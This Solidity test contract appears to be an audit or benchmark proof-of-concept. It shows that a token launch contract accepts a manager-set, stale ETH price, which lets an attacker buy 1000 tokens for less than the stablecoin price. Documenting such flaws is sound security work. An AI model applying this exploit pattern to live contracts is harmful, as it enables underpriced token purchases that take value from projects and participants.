// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_31_L08_r1 is ExhibitHarness {
    MockERC20 internal ethCurrency;
    address internal attacker = address(0xA11CE);
    bytes32 internal constant ATTACKER_USER_ID = bytes32(uint256(99));
    bytes32 internal constant ATTACKER_PART_ID = bytes32(uint256(0x1234));
    uint256 internal constant STALE_PRICE_BPS = 5 * 10 ** 14; // 0.0005 ETH per token

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Setup: launch group with stablecoin at 1:1
        _setupLaunchGroup();

        // Deploy ETH currency and add with stale price
        ethCurrency = new MockERC20();
        _addEthCurrency();

        // Register attacker and measure tokens before funds move
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(ethCurrency));

        // Fund attacker with ETH
        ethCurrency.transfer(attacker, 1000 * 10 ** 18);

        // Attacker participates with ETH at stale price
        _attackWithEth();

        // Assert: attacker got tokens at stale rate
        uint256 tokens = launch.getUserTokensByLaunchGroup(testLaunchGroupId, ATTACKER_USER_ID);
        assertEq(tokens, 1000 * 10 ** 18, "attacker should have tokens at stale rate");

        // Assert: stale ETH cost is cheaper than stablecoin cost for same tokens
        uint256 ethCost = _getCurrencyAmount(testLaunchGroupId, address(ethCurrency), 1000 * 10 ** 18);
        uint256 stableCost = _getCurrencyAmount(testLaunchGroupId, address(currency), 1000 * 10 ** 18);
        assertLt(ethCost, stableCost, "stale ETH should be cheaper than stablecoin");
    }

    function _addEthCurrency() internal {
        CurrencyConfig memory config = CurrencyConfig({
            tokenPriceBps: STALE_PRICE_BPS,
            isEnabled: true
        });
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(testLaunchGroupId, address(ethCurrency), config);
        vm.stopPrank();
    }

    function _attackWithEth() internal {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: ATTACKER_PART_ID,
            userId: ATTACKER_USER_ID,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** 18,
            currency: address(ethCurrency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));
        uint256 cost = _getCurrencyAmount(testLaunchGroupId, address(ethCurrency), 1000 * 10 ** 18);

        vm.startPrank(attacker);
        ethCurrency.approve(address(launch), cost);
        launch.participate(request, signature);
        vm.stopPrank();
    }
}
